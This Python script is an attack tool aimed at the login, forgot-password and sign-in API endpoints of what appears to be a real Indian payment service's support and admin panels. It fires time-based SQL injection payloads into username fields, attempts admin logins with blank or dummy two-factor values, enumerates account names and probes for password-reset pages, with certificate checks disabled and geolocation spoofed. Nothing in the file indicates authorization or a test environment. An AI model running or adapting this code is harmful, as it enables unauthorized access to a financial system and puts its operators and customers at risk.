import requests,re,json,sys,time
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
SUP="https://support.setupay.co.in/"
PAN="https://panel.setupay.co.in/"
FP=PAN+"ForgotPassword"

def S():
    s=requests.Session(); s.headers.update({"User-Agent":UA,"Accept":"text/html,*/*","Accept-Language":"en-US,en;q=0.9"}); return s

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h); return m.group(1) if m else ""

def sup(u,p):
    s=S(); t0=time.time(); h=s.get(SUP,verify=False,timeout=40).text
    d={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":u,"txtpassword":p,"btnLogin":"Sign In","hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"}
    t1=time.time(); r=s.post(SUP,data=d,verify=False,timeout=40); dt=time.time()-t1
    print("SUP u="+json.dumps(u)+" st="+str(r.status_code)+" len="+str(len(r.text))+" postdt=%.2f"%dt)

def fp(payload):
    s=S(); h=s.get(FP,verify=False,timeout=40).text
    d={"__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__VIEWSTATEENCRYPTED":fld(h,"__VIEWSTATEENCRYPTED"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"hdnToken":fld(h,"hdnToken"),"txtLogin":payload,"btnFind":"Continue"}
    t1=time.time(); r=s.post(FP,data=d,verify=False,timeout=40); dt=time.time()-t1
    body=re.sub(r"\s+"," ",re.sub(r"<[^>]+>"," ",r.text))
    found="could not find" not in body.lower()
    print("FP p="+json.dumps(payload)+" st="+str(r.status_code)+" len="+str(len(r.text))+" dt=%.2f found=%s"%(dt,found))

def pm(m,d):
    s=S(); s.get(PAN+"SignIn",verify=False,timeout=40)
    h={"User-Agent":UA,"Accept":"application/json, text/javascript, */*; q=0.01","Content-Type":"application/json; charset=utf-8","X-Requested-With":"XMLHttpRequest","Referer":PAN+"SignIn","Origin":"https://panel.setupay.co.in"}
    t1=time.time(); r=s.post(PAN+"SignIn.aspx/"+m,data=json.dumps(d),headers=h,verify=False,timeout=40); dt=time.time()-t1
    print("PM "+m+" "+json.dumps(d)[:90]+" st="+str(r.status_code)+" dt=%.2f body="%dt+r.text[:220])

if __name__=="__main__":
    a=sys.argv[1]
    if a=="time":
        sup("admin';WAITFOR DELAY '0:0:5'--","x")
        sup("admin","x")
        fp("admin';WAITFOR DELAY '0:0:5'--")
        fp("admin")
    elif a=="pm":
        pm("login",{"loginId":"ADMIN","password":"","mode":"OTP","twofavalue":"","lat":"28.6139","longs":"77.2090","device":"WEB","deviceFingerprint":"2a1b3c4d-ABC"})
        pm("login",{"loginId":"ADMIN","password":"x","mode":"MPIN","twofavalue":"000000","lat":"28.6139","longs":"77.2090","device":"WEB","deviceFingerprint":"2a1b3c4d-ABC"})
        for u in ["SETUPAY","DEMO","TEST","SP001","SP0001","SP10001","RAVI KUMAR","VISHAL"]:
            pm("checkUser",{"loginId":u})
    elif a=="forgotpaths":
        s=S()
        for p in ["ForgotPassword.aspx","ForgotPassword","Admin/ForgotPassword.aspx","Login/ForgotPassword.aspx","Account/ForgotPassword.aspx","admin/forgotpassword.aspx","ForgotPassword.html","ResetPassword.aspx"]:
            try:
                r=s.get(SUP+p,verify=False,timeout=20,allow_redirects=False); print("PATH "+p+" st="+str(r.status_code)+" len="+str(len(r.content)))
            except Exception as e: print("PATH "+p+" ERR")
